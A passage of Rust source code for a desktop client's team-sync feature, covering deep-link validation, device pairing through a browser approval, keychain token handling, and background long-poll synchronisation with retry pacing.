    // The apply-status receipt rides the usage POST (spec W5). An older server ignores the extra
    // key; a client without instructions omits it entirely.
    if let Some(status) = instructions_status {
        body["instructionsStatus"] = status.clone();
    }
    // Screening-policy apply receipt (SOU-339): as-enforced values of the four safety flags.
    // Same ride-on-usage / ignore-if-unknown pattern as instructions.
    if let Some(status) = policy_status {
        body["policyStatus"] = status.clone();
    }
    match agent(server_url)
        .post(&url)
        .set_header("authorization", &format!("Bearer {token}"))
        .send_json(body)
        .retain_status_body()
    {
        Ok(resp) => {
            require_no_redirect(resp)?;
            Ok(true)
        }
        Err(crate::http_client::Error::Status(404 | 405, _)) => Ok(false),
        Err(e) => Err(stringify(e)),
    }
}

#[cfg(test)]
#[test]
fn connect_errors_keep_socket_wording_in_team_messages() {
    let io = std::io::Error::from(std::io::ErrorKind::ConnectionRefused);
    let expected = format!("could not reach the team server: {io}");
    let error = crate::http_client::mark_connect_failure(ureq::Error::Io(io));
    assert_eq!(
        stringify(crate::http_client::Error::Transport(error)),
        expected
    );
}

fn stringify(e: crate::http_client::Error) -> String {
    match e {
        crate::http_client::Error::Status(code, resp) => {
            let msg = resp.into_body().read_to_string().unwrap_or_default();
            format!("server returned {code}: {}", msg.trim())
        }
        crate::http_client::Error::Transport(t) => format!(
            "could not reach the team server: {}",
            crate::http_client::transport_error_message(&t)
        ),
    }
}

/// Deep links contain only an origin and team identifier, never executable config or tokens.
/// A portal link for this installation's existing Team opens it without replacing
/// the connection or resetting local review/authentication. This is not a health check.
pub fn pair_target_is_current(reg: &Registry, origin: &str, team: &str) -> bool {
    reg.team.as_ref().is_some_and(|current| {
        current.team_id == team
            && current.server_url.trim_end_matches('/') == origin.trim_end_matches('/')
    })
}

pub fn parse_pair_link(raw: &str) -> Option<(String, String)> {
    let url = url::Url::parse(raw).ok()?;
    if url.scheme() != "toolport"
        || url.host_str() != Some("teams")
        || url.path() != "/connect"
        || url.fragment().is_some()
    {
        return None;
    }
    let query = url.query_pairs().collect::<Vec<_>>();
    if query.len() != 2 {
        return None;
    }
    let origin = query.iter().find(|(k, _)| k == "origin")?.1.to_string();
    let team = query.iter().find(|(k, _)| k == "team")?.1.to_string();
    let u = url::Url::parse(&origin).ok()?;
    if u.path() != "/"
        || u.query().is_some()
        || u.fragment().is_some()
        || !u.username().is_empty()
        || u.password().is_some()
        || require_secure_team_url(&origin).is_err()
        || team.is_empty()
        || team.len() > 128
        || !team
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
    {
        return None;
    }
    Some((u.origin().ascii_serialization(), team))
}
fn device_name() -> Option<String> {
    std::env::var("COMPUTERNAME")
        .ok()
        .or_else(|| std::env::var("HOSTNAME").ok())
        .or_else(|| {
            std::fs::read_to_string("/etc/hostname")
                .ok()
                .map(|s| s.trim().to_string())
        })
}

fn pairing_body(
    team: &str,
    challenge: &str,
    device_name: Option<&str>,
    os: &str,
    app_version: &str,
) -> Value {
    let truncate = |value: &str| value.chars().take(128).collect::<String>();
    let mut body = json!({"teamId":team, "challenge":challenge, "os":truncate(os), "appVersion":truncate(app_version)});
    if let Some(name) = device_name.filter(|name| !name.trim().is_empty()) {
        body["deviceName"] = json!(truncate(name));
    }
    body
}

static PAIRING_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());
/// Returned by [`pair_device`] when the person cancelled the request in the app.
pub const PAIRING_CANCELLED: &str = "Connection request cancelled.";
/// Runs only after the native UI confirms the origin. The verifier never leaves this
/// process except in a POST to the same origin; browser URLs carry an opaque transaction.
/// Setting `cancel` stops polling; the unredeemed transaction expires on the server.
pub fn pair_device(
    origin: &str,
    team: &str,
    cancel: &std::sync::atomic::AtomicBool,
    show_challenge: impl Fn(&str, &str),
) -> Result<Registry, String> {
    let _pair = PAIRING_LOCK
        .try_lock()
        .map_err(|_| "A Toolport connection is already waiting for browser approval.")?;
    require_secure_team_url(origin)?;
    let verifier = format!(
        "{}{}",
        crate::team_activity::new_device_id()?,
        crate::team_activity::new_device_id()?
    );
    let challenge = crate::registry::sha256_hex(&verifier);
    let response = agent(origin)
        .post(&format!("{}/pairing/start", base(origin)))
        .send_json(pairing_body(
            team,
            &challenge,
            device_name().as_deref(),
            std::env::consts::OS,
            env!("CARGO_PKG_VERSION"),
        ))
        .retain_status_body()
        .map_err(stringify)?;
    let data: Value = require_no_redirect(response)?
        .into_body()
        .with_config()
        .limit(u64::MAX)
        .read_json()
        .map_err(|e| e.to_string())?;
    let transaction = data["transaction"]
        .as_str()
        .filter(|id| id.len() == 64 && id.bytes().all(|b| b.is_ascii_hexdigit()))
        .ok_or("Invalid pairing transaction")?;
    let browser = format!("{}/#pair={transaction}", base(origin));
    show_challenge(&browser, &challenge[..8]);
    let cancelled = || cancel.load(std::sync::atomic::Ordering::SeqCst);
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(300);
    while std::time::Instant::now() < deadline {
        if cancelled() {
            return Err(PAIRING_CANCELLED.into());
        }
        let response = agent(origin)
            .post(&format!("{}/pairing/{transaction}/poll", base(origin)))
            .send_json(json!({"verifier":verifier}))
            .retain_status_body()
            .map_err(stringify)?;
        let data: Value = require_no_redirect(response)?
            .into_body()
            .with_config()
            .limit(u64::MAX)
            .read_json()
            .map_err(|e| e.to_string())?;
        if let Some(code) = data["connectCode"].as_str() {
            match connect(origin, code, None)? {
                ConnectOutcome::Connected(_) => {
                    sync_now()?;
                    return crate::registry::load();
                }
                _ => return Err("Unexpected approval state".into()),
            }
        }
        // Poll every two seconds, but notice a cancellation sooner.
        for _ in 0..10 {
            if cancelled() {
                return Err(PAIRING_CANCELLED.into());
            }
            std::thread::sleep(std::time::Duration::from_millis(200));
        }
    }
    Err("Connection request expired. Choose Connect Toolport again.".into())
}

// --- orchestration (HTTP + merge + persist) ---

/// Outcome of a connect attempt: either fully joined, or held pending admin approval.
pub enum ConnectOutcome {
    /// Joined and merged; carries the config-merge result for the review prompt.
    Connected(MergeOutcome),
    /// The link requires approval. Nothing was stored locally (no token, no connection); the
    /// caller polls `request_token` via [`poll_join`] until an admin acts.
    Pending { request_token: String },
}

/// Join a team: redeem the code, and for a normal join vault the token, record the connection,
/// and do the first pull + merge. An approval-gated link returns `Pending` and stores nothing.
pub fn connect(
    server_url: &str,
    invite_code: &str,
    member_name: Option<&str>,
) -> Result<ConnectOutcome, String> {
    match join(server_url, invite_code, member_name)? {
        JoinResult::Joined(joined) => {
            complete_join(server_url, member_name, joined).map(ConnectOutcome::Connected)
        }
        JoinResult::Pending { request_token } => Ok(ConnectOutcome::Pending { request_token }),
    }
}

/// Finalize an approved join: vault the token, record the connection, and do the first
/// pull + merge. Shared by the direct-connect and approval-poll paths.
fn complete_join(
    server_url: &str,
    member_name: Option<&str>,
    joined: Joined,
) -> Result<MergeOutcome, String> {
    save_token(&joined.member_token)?;
    // The token is now in the keychain. Any failure past this point must clear it,
    // or we'd orphan a live bearer token with no local record of the connection.
    finish_connect(server_url, member_name, joined)
        .map(|(_conn, outcome)| outcome)
        .inspect_err(|_| {
            let _ = clear_token();
        })
}

/// Carry this machine's own bookkeeping into a reconnected session. The fresh
/// connection's role, token-derived status and names win; a stale status error
/// from the lost session does not carry over.
fn keep_local_bookkeeping(conn: &mut TeamConnection, previous: TeamConnection) {
    conn.managed_server_ids = previous.managed_server_ids;
    conn.reporting_device_id = previous.reporting_device_id;
    conn.usage_reported = previous.usage_reported;
    conn.last_version = previous.last_version;
    conn.last_etag = previous.last_etag;
    conn.team_instructions_content = previous.team_instructions_content;
    conn.team_instructions_version = previous.team_instructions_version;
    conn.team_instructions_targets = previous.team_instructions_targets;
    conn.call_audit_export_cursor = previous.call_audit_export_cursor;
    conn.call_audit_export = previous.call_audit_export;
    for (key, value) in previous.unknown_fields {
        if key != "accountStatusError" {
            conn.unknown_fields.entry(key).or_insert(value);
        }
    }
}

fn finish_connect(
    server_url: &str,
    member_name: Option<&str>,
    joined: Joined,
) -> Result<(TeamConnection, MergeOutcome), String> {
    let mut conn = TeamConnection {
        server_url: base(server_url),
        team_id: joined.team_id.clone(),
        role: joined.role.clone(),
        member_name: member_name.map(String::from),
        last_version: 0,
        last_etag: None,
        usage_reported: HashMap::new(),
        managed_server_ids: HashMap::new(),
        reporting_device_id: crate::team_activity::new_device_id()?,
        team_name: None,
        account_linked: None,
        team_instructions_content: None,
        team_instructions_version: 0,
        team_instructions_targets: Vec::new(),
        team_instructions_reported: None,
        team_instructions_reported_at: None,
        team_policy_reported: None,
        team_policy_reported_at: None,
        call_audit_export_cursor: None,
        call_audit_export: false,
        rate_limits: Vec::new(),
        unknown_fields: Default::default(),
    };
    // Pull BEFORE loading the registry, then load a FRESH copy AFTER the (possibly
    // multi-second) network round trip and apply onto that — mirroring `sync_inner`.
    // Loading first and saving here would clobber any change another command made to the
    // registry while we were waiting on the join window's pull.
    match fetch_account_status(&conn, &joined.member_token) {
        Ok(Some(status)) => {
            conn.unknown_fields.insert("accountStatus".into(), status);
        }
        Ok(None) => {}
        Err(error) => {
            conn.unknown_fields
                .insert("accountStatusError".into(), json!(error));
        }
    }
    let personal = conn.role == "admin"
        && conn
            .unknown_fields
            .get("accountStatus")
            .is_some_and(|s| s["personalSync"] == true);
    let delivery_blocked = conn
        .unknown_fields
        .get("accountStatus")
        .is_some_and(|s| s["canReceiveConfig"] == false);
    let pulled = if delivery_blocked {
        None
    } else if personal {
        let (version, config) =
            fetch_personal_config(server_url, &joined.team_id, &joined.member_token)?;
        Some((version, config, None))
    } else {
        pull_config(
            &base(server_url),
            &joined.team_id,
            &joined.member_token,
            0,
            None,
            0,
        )?
    };
    if let Ok(MembershipCheck::Active {
        team_name,
        account_linked,
        ..
    }) = fetch_me(server_url, &joined.team_id, &joined.member_token)
    {
        conn.team_name = team_name;
        conn.account_linked = account_linked;
    }
    let labels = match pulled.as_ref() {
        Some((version, _, _)) => {
            fetch_change_labels(&conn, &joined.member_token, 0, *version).unwrap_or_default()
        }
        None => vec![],
    };
    // Load-modify-save the fresh registry under the cross-process lock, so a concurrent write
    // during the join window's pull isn't reverted (SOU-23).
    let (reg, outcome) = crate::registry::update(|reg| {
        // Signing in again to the same account on the same service reconnects
        // this machine. Its servers, approvals and sync bookkeeping stay; only
        // a different account or service starts over.
        let reconnect = reg.team.as_ref().is_some_and(|previous| {
            previous.team_id == conn.team_id && base(&previous.server_url) == conn.server_url
        });
        let was_personal = reconnect && crate::personal_sync::is_personal(reg);
        if reconnect {
            keep_local_bookkeeping(&mut conn, reg.team.take().expect("checked above"));
        } else if let Some(previous) = reg.team.as_ref().map(|t| t.team_id.clone()) {
            remove_team(reg, &previous);
        }
        reg.team = Some(conn);
        crate::personal_sync::mode_changed(reg, was_personal)?;
        if reconnect {
            crate::personal_sync::clear_sign_in_required(reg)?;
        }
        let mut outcome = MergeOutcome::default();
        if let Some((version, cfg, etag)) = pulled {
            outcome = if crate::personal_sync::is_personal(reg) {
                crate::personal_sync::apply(reg, &cfg, version)?
            } else {
                stage_team_config(reg, &joined.team_id, &cfg, version, &labels)?
            };
            if let Some(t) = reg.team.as_mut() {
                t.last_version = version;
                t.last_etag = etag;
            }
        }
        Ok(outcome)
    })?;
    let conn = reg
        .team
        .clone()
        .ok_or_else(|| "team connection lost after save".to_string())?;
    Ok((conn, outcome))
}

/// Pull the latest team config and merge it. `Ok(None)` if nothing changed.
/// The result of a sync.
pub enum SyncResult {
    /// The member was removed from the team; the local team servers, connection, and
    /// token have already been cleared (via `disconnect`).
    Removed,
    /// Still a member. `role` is the current role (refreshed even on a config 304),
    /// `role_changed` flags a promotion/demotion, and `applied` is `Some` only when the
    /// shared config actually changed this sync.
    Ok {
        role: String,
        role_changed: bool,
        applied: Option<(i64, MergeOutcome)>,
    },
}

pub fn sync_now() -> Result<SyncResult, String> {
    let result = sync_recorded(0, true);
    crate::personal_sync::record_error(result.as_ref().err().map(String::as_str));
    result
}

/// Long-polling variant of [`sync_now`] for a team member: the config pull parks on the
/// server for up to `wait_secs`, returning the instant the team's config view changes. Every
/// call runs the membership and account checks first. A personal sync does not long poll
/// here; the shells' background loop ([`background_sync`]) waits for it instead.
pub fn sync_wait(wait_secs: u64) -> Result<SyncResult, String> {
    let result = sync_recorded(wait_secs, true);
    crate::personal_sync::record_error(result.as_ref().err().map(String::as_str));
    result
}

/// One step of the background sync both shells run on their timers. Nobody
/// asked for it, so it must never ask to unlock the keyring: `None` means it
/// did not run, and the caller tries again on its next tick without an error.
pub fn background_sync(wait_secs: u64) -> Option<Result<SyncResult, String>> {
    if crate::secrets::store_would_prompt() {
        return None;
    }
    background_sync_step(wait_secs)
}

/// The step itself. The keyring can lock after the check above (while this
/// waits for another sync, or during the long poll), so every keyring call in
/// it is made without asking; one that failed because the keyring locked
/// meanwhile is a skipped step, not an error.
fn background_sync_step(wait_secs: u64) -> Option<Result<SyncResult, String>> {
    background_step_with(&Pace::background(wait_secs))
}

fn background_step_with(pace: &Pace) -> Option<Result<SyncResult, String>> {
    let result = crate::secrets::without_prompts(|| background_round(pace));
    if result.is_err() && crate::secrets::store_would_prompt() {
        return None;
    }
    crate::personal_sync::record_error(result.as_ref().err().map(String::as_str));
    Some(result)
}

/// How often an idle background sync repeats the membership, account status,
/// activation and usage requests. They also run on the first sync of a
/// connection, after any failed sync, and the activation and usage reports
/// after a config change. The service reports a device it has not heard from in
/// five minutes as out of contact, so this stays well under that.
const BACKGROUND_EXTRAS: std::time::Duration = std::time::Duration::from_secs(2 * 60);

/// Timing of one background step. Tests shorten it; the shells use
/// [`Pace::background`].
struct Pace {
    /// How long the service may hold a long poll.
    wait: std::time::Duration,
    /// How often a personal wait checks this machine for a new edit.
    tick: std::time::Duration,
    extras_every: std::time::Duration,
    /// One second of the failure schedule in [`retry_delay_seconds`].
    retry_unit: std::time::Duration,
}

impl Pace {
    fn background(wait_secs: u64) -> Self {
        Self {
            wait: std::time::Duration::from_secs(wait_secs),
            tick: std::time::Duration::from_millis(500),
            extras_every: BACKGROUND_EXTRAS,
            retry_unit: std::time::Duration::from_secs(1),
        }
    }
    fn wait_secs(&self) -> u64 {
        self.wait.as_secs()
    }
    /// The same 15, 30 and 60 second steps the shells wait after a failed sync.
    fn retry(&self, failures: u32) -> std::time::Duration {
        self.retry_unit * u32::try_from(retry_delay_seconds(failures)).unwrap_or(u32::MAX)
    }
}

/// What the background loop knows about the current connection between steps.
/// Times use this process's monotonic clock, so a wall clock set backwards
/// cannot hold the periodic checks off.
#[derive(Default)]
struct BackgroundState {
    connection: (String, String, String),
    extras_at: Option<std::time::Instant>,
    failed: bool,
    /// Periodic checks in a row that left the account status unknown.
    status_failures: u32,
    /// Long polls in a row that failed.
    wait_failures: u32,
    /// Until then a personal wait only watches for local edits, without a
    /// long poll: after a failed poll, or one that reported a change that
    /// was not there.
    rest_until: Option<std::time::Instant>,
    /// Personal edits that were ready to publish when the last full sync began.
    handed_off: BTreeMap<String, crate::personal_sync::Mutation>,
}

impl BackgroundState {
    fn checks_due(&self, reg: &Registry, pace: &Pace) -> bool {
        let Some(at) = self.extras_at else {
            return true;
        };
        let since = at.elapsed();
        // An account status that failed or went missing is asked again on the
        // failure schedule, then at the usual interval, so a passing hiccup
        // clears in seconds and a status endpoint that stays down is not asked
        // on every step.
        self.failed
            || since >= pace.extras_every
            || (account_status_unsettled(reg)
                && self.status_failures <= 3
                && since >= pace.retry(self.status_failures.max(1)))
    }
}

/// The last account status check failed, or found no status once (a second
/// miss settles it).
fn account_status_unsettled(reg: &Registry) -> bool {
    reg.team.as_ref().is_some_and(|t| {
        t.unknown_fields.contains_key("accountStatusError")
            || t.unknown_fields
                .get("accountStatusMissingCount")
                .and_then(Value::as_u64)
                == Some(1)
    })
}

static BACKGROUND: std::sync::Mutex<Option<BackgroundState>> = std::sync::Mutex::new(None);

fn connection_identity(conn: &TeamConnection) -> (String, String, String) {
    (
        conn.server_url.clone(),
        conn.team_id.clone(),
        conn.reporting_device_id.clone(),
    )
}

fn with_background<T>(conn: &TeamConnection, f: impl FnOnce(&mut BackgroundState) -> T) -> T {
    let mut guard = BACKGROUND
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    let identity = connection_identity(conn);
    if guard.as_ref().is_none_or(|s| s.connection != identity) {
        *guard = Some(BackgroundState {
            connection: identity,
            ..Default::default()
        });
    }
    f(guard.as_mut().expect("set above"))
}

/// Personal edits old enough to publish. A newer edit to the same server is a
/// different mutation, so it counts as new even under a known id.
fn ready_edits(reg: &Registry, now: i64) -> BTreeMap<String, crate::personal_sync::Mutation> {
    crate::personal_sync::state(reg)
        .map(|st| st.pending)
        .unwrap_or_default()
        .into_iter()
        .filter(|(_, m)| now - m.at >= crate::personal_sync::PUBLISH_SETTLE_MS)
        .collect()
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Wake {
    /// The wait ended with nothing new here or on the service.
    Quiet,
    /// A local edit is ready to publish, or this machine left the connection.
    Local,
    /// The service answered that the config changed.
    Remote,
    /// The long poll failed.
    Failed,
}

/// Watch for a local edit to publish while a long poll waits for a remote
/// change. A personal sync has no long poll of its own, so without this the
/// loop ran a full sync every few seconds. The long poll runs on its own
/// thread so a local edit does not wait for it to return; an abandoned poll
/// ends on its own when the service answers it. Until `rest_until` it only
/// watches for local edits. Also returns when the wait would have ended had
/// the service held the poll.
fn wait_for_personal_change(
    conn: &TeamConnection,
    token: &str,
    pace: &Pace,
    rest_until: Option<std::time::Instant>,
) -> (Wake, Option<std::time::Instant>) {
    let registry_path = crate::registry::resolved_path();
    let stamp = |path: &Option<std::path::PathBuf>| {
        path.as_ref()
            .and_then(|p| std::fs::metadata(p).ok())
            .map(|m| (m.modified().ok(), m.len()))
    };
    let mut seen_stamp = None;
    let mut edits = BTreeMap::new();
    let mut poll: Option<std::sync::mpsc::Receiver<Result<bool, String>>> = None;
    // Set when the poll starts: an unchanged answer before then is an older
    // service that does not hold requests, and the step still lasts until it.
    let mut deadline: Option<std::time::Instant> = None;
    loop {
        let current = stamp(&registry_path);
        if seen_stamp.as_ref() != Some(&current) {
            seen_stamp = Some(current);
            match crate::registry::load() {
                Ok(reg)
                    if crate::personal_sync::is_personal(&reg)
                        && reg.team.as_ref().is_some_and(|t| {
                            connection_identity(t) == connection_identity(conn)
                        }) =>
                {
                    edits = crate::personal_sync::state(&reg)
                        .map(|st| st.pending)
                        .unwrap_or_default();
                }
                // Signed out, switched account or no longer personal.
                _ => return (Wake::Local, deadline),
            }
        }
        let now = now_ms();
        let handed_off = with_background(conn, |s| s.handed_off.clone());
        if edits.iter().any(|(id, m)| {
            now - m.at >= crate::personal_sync::PUBLISH_SETTLE_MS && handed_off.get(id) != Some(m)
        }) {
            return (Wake::Local, deadline);
        }
        let at = std::time::Instant::now();
        match (&poll, deadline) {
            (Some(rx), _) => match rx.recv_timeout(pace.tick) {
                Ok(Ok(true)) => return (Wake::Remote, deadline),
                Ok(Err(_)) | Err(std::sync::mpsc::RecvTimeoutError::Disconnected) => {
                    return (Wake::Failed, deadline)
                }
                Ok(Ok(false)) => poll = None,
                Err(std::sync::mpsc::RecvTimeoutError::Timeout) => {}
            },
            (None, Some(deadline)) => {
                let left = deadline.saturating_duration_since(at);
                if left.is_zero() {
                    return (Wake::Quiet, Some(deadline));
                }
                std::thread::sleep(pace.tick.min(left));
            }
            (None, None) => match rest_until.filter(|until| *until > at) {
                Some(until) => std::thread::sleep(pace.tick.min(until - at)),
                None => {
                    deadline = Some(at + pace.wait);
                    poll = Some(spawn_personal_wait(conn, token, pace));
                }
            },
        }
    }
}

fn spawn_personal_wait(
    conn: &TeamConnection,
    token: &str,
    pace: &Pace,
) -> std::sync::mpsc::Receiver<Result<bool, String>> {
    let (tx, rx) = std::sync::mpsc::channel();
    let (server_url, team_id, token) = (
        conn.server_url.clone(),
        conn.team_id.clone(),
        token.to_string(),
    );
    let etag = personal_etag(&server_url, &team_id, conn.last_version);
    let wait_secs = pace.wait_secs().max(1);
    std::thread::spawn(move || {
        let _ = tx.send(wait_personal_config(
            &server_url,
            &team_id,
            &token,
            etag.as_deref(),
            wait_secs,
        ));
    });
    rx
}

/// One background step. A team member's sync waits on the service itself. A
/// personal sync first waits here for a local edit or a remote change and runs
/// the full sync only when there is one, or when its periodic checks are due.
fn background_round(pace: &Pace) -> Result<SyncResult, String> {
    let reg = crate::registry::load()?;
    let conn = reg.team.clone().ok_or("not connected to a team")?;
    let personal = crate::personal_sync::is_personal(&reg);
    let (mut extras, rest_until) = with_background(&conn, |s| {
        let extras = s.checks_due(&reg, pace);
        // A rest outlasts a round of checks; it applies to the next wait.
        (extras, if extras { None } else { s.rest_until.take() })
    });
    let mut wake = None;
    let mut deadline = None;
    if personal && !extras {
        let token =
            load_token()?.ok_or("Sync sign-in is missing from this machine. Sign in again.")?;
        let woke;
        (woke, deadline) = wait_for_personal_change(&conn, &token, pace, rest_until);
        match woke {
            Wake::Quiet => {
                with_background(&conn, |s| s.wait_failures = 0);
                crate::team_sync_status::record(&conn, Ok(()))?;
                crate::personal_sync::note_synced(&conn)?;
                return Ok(SyncResult::Ok {
                    role: conn.role.clone(),
                    role_changed: false,
                    applied: None,
                });
            }
            Wake::Remote => with_background(&conn, |s| s.wait_failures = 0),
            // The first failed poll in a row runs the checks, which report a
            // revoked device or a lost active device with the account's reason.
            Wake::Failed => {
                extras = with_background(&conn, |s| {
                    s.wait_failures = s.wait_failures.saturating_add(1);
                    s.wait_failures == 1
                })
            }
            Wake::Local => {}
        }
        wake = Some(woke);
    }
    let mut applied_before = conn.last_version;
    if personal {
        let fresh = crate::registry::load()?;
        // Signed out or switched accounts while waiting: the next step starts over.
        let Some(team) = fresh
            .team
            .as_ref()
            .filter(|t| connection_identity(t) == connection_identity(&conn))
        else {
            return Ok(SyncResult::Ok {
                role: conn.role.clone(),
                role_changed: false,
                applied: None,
            });
        };
        applied_before = team.last_version;
        let ready = ready_edits(&fresh, now_ms());
        with_background(&conn, |s| s.handed_off = ready);
    }
    let started = std::time::Instant::now();
    let result = sync_recorded(pace.wait_secs(), extras);
    let unsettled = extras
        && result.is_ok()
        && crate::registry::load().is_ok_and(|r| account_status_unsettled(&r));
    let moved = matches!(
        &result,
        Ok(SyncResult::Ok { applied: Some((version, _)), .. }) if *version != applied_before
    );
    with_background(&conn, |s| {
        s.failed = result.is_err();
        if extras && result.is_ok() {
            s.extras_at = Some(started);
            s.status_failures = if unsettled {
                s.status_failures.saturating_add(1)
            } else {
                0
            };
        }
        if wake.is_none() {
            return;
        }
        s.rest_until = match wake {
            // A failed poll is paced like a failed sync even when the sync
            // after it worked, so a proxy that cuts held requests cannot turn
            // the loop into a fast one. Sync still works, only slower, so it
            // is not shown as an error.
            Some(Wake::Failed) => Some(std::time::Instant::now() + pace.retry(s.wait_failures)),
            // The service said the config changed, but it had not. Its ETag
            // never matches (missing, or rewritten by a proxy), so rest until
            // the poll would have ended, as after an unchanged answer.
            Some(Wake::Remote) if result.is_ok() && !moved => deadline,
            _ => None,
        };
    });
    result
}

/// Bounded retry pacing for native lifecycle owners; independent of window visibility.
pub fn sync_retry_seconds(reg: &Registry, failures: u32) -> u64 {
    if crate::personal_sync::is_personal(reg)
        && reg
            .team
            .as_ref()
            .is_some_and(|t| t.unknown_fields["accountStatus"]["canReceiveConfig"] == false)
    {
        60 * (1u64 << failures.saturating_sub(1).min(4))
    } else {
        retry_delay_seconds(failures)
    }
}
/// The app-side pairing link for reconnecting this machine to its own account.
pub fn reconnect_link(origin: &str, team: &str) -> Result<String, String> {
    require_secure_team_url(origin)?;
    let mut url = url::Url::parse("toolport://teams/connect").map_err(|e| e.to_string())?;
    url.query_pairs_mut()
        .append_pair("origin", origin.trim().trim_end_matches('/'))
        .append_pair("team", team);
    Ok(url.to_string())
}
pub fn sync_sign_in_url(origin: &str) -> Result<String, String> {
    require_secure_team_url(origin)?;
    let mut url = url::Url::parse(origin.trim()).map_err(|e| e.to_string())?;
    url.set_query(Some("intent=pro&from=app-sync"));
    url.set_fragment(None);
    Ok(url.to_string())
}
pub fn pairing_confirm_copy(origin: &str, connected: bool) -> String {
    if connected {
        crate::i18n::trf("Sync service: {origin}\n\nOnly continue if you trust this address. Your browser will show your account and setup before approval. Signing in replaces this machine's current sync connection.", &[("origin", origin)])
    } else {
        crate::i18n::trf("Sync service: {origin}\n\nOnly continue if you trust this address. Your browser will show your account and setup before approval.", &[("origin", origin)])
    }
}

pub fn retry_delay_seconds(failures: u32) -> u64 {
    if failures == 0 {
        3
    } else {
        15 * (1u64 << failures.saturating_sub(1).min(2))
    }
}

static SYNC_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

/// `extras` runs the membership and account status checks and the activation
/// and usage reports; a background step skips them between their intervals.
fn sync_recorded(wait_secs: u64, extras: bool) -> Result<SyncResult, String> {
    let _sync = SYNC_LOCK
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    // One-time migration for clients connected before operational receipts existed.
    crate::registry::update(|reg| {
        if let Some(team) = &mut reg.team {
            if team.reporting_device_id.is_empty() {
                team.reporting_device_id = crate::team_activity::new_device_id()?;
                // Re-fetch once to establish the raw shared-server mapping.
                team.last_etag = Some("\"identity-migration\"".into());
            }
        }
        Ok(())
    })?;
    let conn = crate::registry::load()?.team;
    let result = sync_inner(wait_secs, extras);
    if let Some(conn) = conn {
        // The status receipt is private local metadata. Keep the network failure
        // visible even if its receipt cannot be saved.
        if let Err(status_error) = crate::team_sync_status::record(
            &conn,
            result.as_ref().map(|_| ()).map_err(|e| e.as_str()),
        ) {
            return Err(match result {
                Err(sync_error) => {
                    format!("{sync_error}. Sync status could not be saved: {status_error}")
                }
                Ok(_) => {
                    format!("Sync completed, but its status could not be saved: {status_error}")
                }
            });
        }
    }
    result
}

fn sync_inner(wait_secs: u64, extras: bool) -> Result<SyncResult, String> {
    // Snapshot only what the network calls need; do NOT hold this copy to save later.
    let conn = {
        let reg = crate::registry::load()?;
        reg.team.clone().ok_or("not connected to a team")?
    };
    let token = load_token()?.ok_or("Sync sign-in is missing from this machine. Sign in again.")?;

    // Between their intervals a background sync keeps the last known membership and
    // account status. Removal, a revoked device and a lost active device still fail the
    // config request itself, and the next sync after any failure runs these checks.
    if !extras {
        let fresh = crate::registry::load()?;
        if !fresh.team.as_ref().is_some_and(|t| {
            t.team_id == conn.team_id
                && t.server_url == conn.server_url
                && t.reporting_device_id == conn.reporting_device_id
        }) {
            return Ok(SyncResult::Ok {
                role: conn.role.clone(),
                role_changed: false,
                applied: None,
            });
        }
        return sync_config(
            conn.role.clone(),
            false,
            &conn,
            &token,
            fresh,
            wait_secs,
            false,
        );
    }

    // Membership heartbeat first. This catches two things a config pull can't: removal
    // (a config pull would just error on the now-invalid token, indistinguishable from a
    // network failure) and a role change (a role change doesn't bump the config version,
    // so the pull returns 304 and the client would keep showing stale admin controls).
    let (role, team_name, account_linked) = match fetch_me(&conn.server_url, &conn.team_id, &token)?
    {
        MembershipCheck::Removed => {
            // Authoritatively removed: tear down the local team so we stop running its
            // servers and stop showing it. `disconnect` reloads + saves the registry.
            disconnect()?;
            return Ok(SyncResult::Removed);
        }
        MembershipCheck::Active {
            role,
            team_name,
            account_linked,
        } => (role, team_name, account_linked),
        // Old server without /me: keep the last-known role and fall through to the pull.
        MembershipCheck::Unsupported => (
            conn.role.clone(),
            conn.team_name.clone(),
            conn.account_linked,
        ),
    };
    let role_changed = role != conn.role;
    let status_result = fetch_account_status(&conn, &token);
    let status = status_result.as_ref().ok().and_then(|v| v.clone());
    let (fresh, _) = crate::personal_sync::remote_update(|| {
        crate::registry::update(|reg| {
            let was_personal = crate::personal_sync::is_personal(reg);
            if let Some(t) = reg.team.as_mut().filter(|t| {
                t.team_id == conn.team_id
                    && t.server_url == conn.server_url
                    && t.reporting_device_id == conn.reporting_device_id
            }) {
                t.role = role.clone();
                t.team_name = team_name.clone();
                t.account_linked = account_linked;
            }
            if reg.team.as_ref().is_some_and(|t| {
                t.team_id == conn.team_id
                    && t.server_url == conn.server_url
                    && t.reporting_device_id == conn.reporting_device_id
            }) {
                apply_account_status(reg, status_result.clone(), was_personal)?;
            }
            Ok(())
        })
    })?;
    if !fresh.team.as_ref().is_some_and(|t| {
        t.team_id == conn.team_id
            && t.server_url == conn.server_url
            && t.reporting_device_id == conn.reporting_device_id
    }) {
        return Ok(SyncResult::Ok {
            role,
            role_changed,
            applied: None,
        });
    }
    if let Some(status) = &status {
        if status["canReceiveConfig"] == false {
            return Err(status["reason"].as_str().unwrap_or("Sync is unavailable on this device. Open Your account to choose your active device.").into());
        }
    }
    sync_config(role, role_changed, &conn, &token, fresh, wait_secs, true)
}

/// The config half of a sync, after membership and account status. `report`
/// sends the activation and usage reports even when no config changed.
fn sync_config(
    role: String,
    role_changed: bool,
    conn: &TeamConnection,
    token: &str,
    fresh: Registry,
    wait_secs: u64,
    report: bool,
) -> Result<SyncResult, String> {
    let (team_name, account_linked) = fresh
        .team
        .as_ref()
        .map(|t| (t.team_name.clone(), t.account_linked))
        .unwrap_or_default();
    if crate::personal_sync::is_personal(&fresh) {
        let personal = fresh.team.as_ref().ok_or("Sign in to sync first")?;
        let before = personal.last_version;
        let result = crate::personal_sync::sync(personal, token)?;
        // A personal sync always reports the version it applied; only a new one
        // is news to the service.
        if report
            || matches!(
                result,
                SyncResult::Ok {
                    applied: Some((version, _)),
                    ..
                } if version != before
            )
        {
            report_activation(personal, token)?;
            report_usage(personal, token)?;
        }
        return Ok(result);
    }

    let pulled = pull_config(
        &conn.server_url,
        &conn.team_id,
        token,
        conn.last_version,
        fresh.team.as_ref().and_then(|t| t.last_etag.as_deref()),
        wait_secs,
    )?;

    let since = member_review(&crate::registry::load()?)?.accepted_version;
    let labels = match pulled.as_ref() {
